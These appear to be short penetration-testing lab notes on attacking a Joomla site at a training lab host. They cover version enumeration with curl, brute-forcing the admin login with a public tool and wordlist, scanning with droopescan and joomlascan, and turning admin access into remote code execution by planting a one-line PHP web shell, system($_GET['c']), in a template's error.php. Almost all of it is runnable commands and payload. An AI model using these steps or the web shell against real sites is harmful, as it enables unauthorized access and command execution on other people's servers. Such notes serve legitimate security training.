# Tip
>If you receive an error stating "An error has occurred. Call to a member function format() on null" after logging in, navigate to "http://dev.inlanefreight.local/administrator/index.php?option=com_plugins" and disable the "Quick Icon - PHP Version Check" plugin. This will allow the control panel to display properly.
# Enum
### manual enum
```
curl -s http://dev.inlanefreight.local/ | grep Joomla
```
version info
```
curl -s http://dev.inlanefreight.local/administrator/manifests/files/joomla.xml
```
default username
```
admin
```
brute-force
```
https://github.com/ajnik/joomla-bruteforce
sudo python3 joomla-brute.py -u http://dev.inlanefreight.local -w /usr/share/metasploit-framework/data/wordlists/http_default_pass.txt -usr admin
```
Tool
```
droopescan scan joomla --url http://dev.inlanefreight.local/
python2 joomlascan.py -u http://dev.inlanefreight.local
```
# Leverage Template to RCE
```
1. login as admin
2. select template
3. modify php file such as error.php
system($_GET['c']);
4. access curl -s http://dev.inlanefreight.local/templates/protostar/error.php?c=id
```
